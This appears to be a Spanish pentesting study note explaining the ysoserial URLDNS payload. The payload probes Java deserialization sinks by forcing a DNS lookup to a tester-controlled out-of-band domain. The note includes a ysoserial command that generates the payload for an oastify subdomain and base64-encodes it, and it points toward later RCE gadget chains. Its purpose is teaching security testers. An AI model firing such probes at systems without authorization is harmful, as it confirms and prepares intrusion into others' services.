---
tags:
  - Web/Red-Team
  - Deserializacion
  - Pentesting/Enumeracion
Descripción: "El payload que confirma un readObject alcanzable sin gadgets en el classpath ni RCE, usando solo HashMap y java.net.URL para forzar un DNS"
Fecha de actualización: 2026-12-03
Nota previa: "[[01 - El modelo de gadget chain - de readObject a RCE]]"
Nota siguiente: "[[03 - Commons-Collections paso a paso]]"
Area: "[[Deserialización avanzada.base|Deserialización avanzada]]"
---
---

Antes de construir una cadena de RCE hay que responder a dos preguntas que suelen ser ciegas: ¿el `readObject` es realmente alcanzable con mi input?, y ¿lo es aunque no vea ninguna respuesta? <mark style="background: #FF5582A6;">`URLDNS` es la sonda que lo confirma sin necesidad de que haya un solo gadget explotable en el `classpath`</mark>, y es casi siempre el primer payload que se lanza contra un sink Java sospechoso.

# El problema que resuelve

Una cadena de RCE depende de qué librerías haya en el `classpath` (Commons-Collections, Spring, etc.). Al principio no lo sabes, y además el endpoint puede ser **ciego**: deserializa pero no devuelve nada útil. Lanzar cadenas de RCE a ciegas es lento y ruidoso. `URLDNS` corta ese nudo porque **solo usa clases del propio JRE** —presentes en cualquier JVM— y su "impacto" es una resolución DNS, observable desde fuera aunque el canal HTTP sea mudo.

# Cómo funciona por dentro

El payload es un `java.util.HashMap` con una única clave de tipo `java.net.URL`. La mecánica encadena dos comportamientos del JRE:

1. `HashMap.readObject()` **recalcula el hash de cada clave** al reconstruir la tabla (porque el tamaño de los buckets depende del hash y no se confía el valor serializado). Para ello llama a `key.hashCode()`.
2. `java.net.URL.hashCode()` **no está precalculado**: la primera vez resuelve el nombre del host —`InetAddress.getByName(host)`— para incorporarlo al hash. Eso es una **consulta DNS**.

<mark style="background: #FFB86CA6;">Resultado: al deserializar el `HashMap`, el servidor hace un DNS lookup del host que tú pusiste en la URL</mark>. Si controlas un dominio con registro de interacciones (Burp Collaborator, `interactsh`, un DNS propio), ves la petición llegar y confirmas que `readObject` se ejecutó.

> [!important]+ El truco que hace que funcione
> `ysoserial` monta la `URL` con un `URLStreamHandler` silencioso (`SilentURLStreamHandler`) que anula la resolución **en el momento de generar** el payload (si no, el DNS saltaría en tu máquina, no en la víctima), y pone el campo `hashCode` de la `URL` a `-1` por reflexión. Como `-1` es el valor "sin calcular", al deserializar en la víctima `URL.hashCode()` se ve obligado a recomputar → resuelve el host → DNS. Es un detalle elegante: el mismo mecanismo que al generar no dispara nada, en destino sí.

# Uso

```shell-session
$ java -jar ysoserial.jar URLDNS "http://caso1.abcd1234.oastify.com" > payload.bin
$ base64 -w0 payload.bin        # si el sink espera Base64 (cookie, parámetro)
```

Se envía ese objeto al sink sospechoso (cookie, cabecera, cuerpo RMI/JMX, campo serializado) y se vigila el receptor OOB. Un **A/AAAA query** hacia tu subdominio único = `readObject` alcanzado.

> [!success]+ Interpretar el resultado
> - **Llega el DNS** → el sink deserializa tu input: hay vulnerabilidad de deserialización confirmada. Siguiente paso: enumerar el `classpath` con GadgetProbe (ver [[07 - ysoserial y GadgetProbe por dentro]]) para elegir la cadena de RCE que las librerías presentes permitan.
> - **No llega** → el input no alcanza un `readObject`, o el egress/DNS está filtrado, o el formato no es el esperado. No descarta el bug por sí solo.

# Matices operativos

- `URLDNS` **no da RCE** ni revela el `classpath`; solo prueba alcance. Es diagnóstico, no explotación.
- Usa un **subdominio único por prueba** (incluye un identificador del punto de inyección) para no confundir qué endpoint resolvió.
- <mark style="background: #FFB8EBA6;">Un DNS cacheado o un resolver corporativo puede retrasar o colapsar varias pruebas</mark>; si el entorno cachea agresivo, varía el host en cada intento.
- En entornos sin egress DNS, URLDNS calla aunque el bug exista. Ahí se recurre a gadgets que produzcan un efecto observable por otra vía (error distinto, tiempo, fichero).

> [!info]+ Fuentes
> Payload y mecánica: [frohoff/ysoserial — `payloads/URLDNS.java`](https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/URLDNS.java). Comportamiento de `URL.hashCode()`: [javadoc de `java.net.URL`](https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/net/URL.html#hashCode()). Descubridor de la técnica: Philippe Arteau (GoSecure), acreditado en el repo de ysoserial.
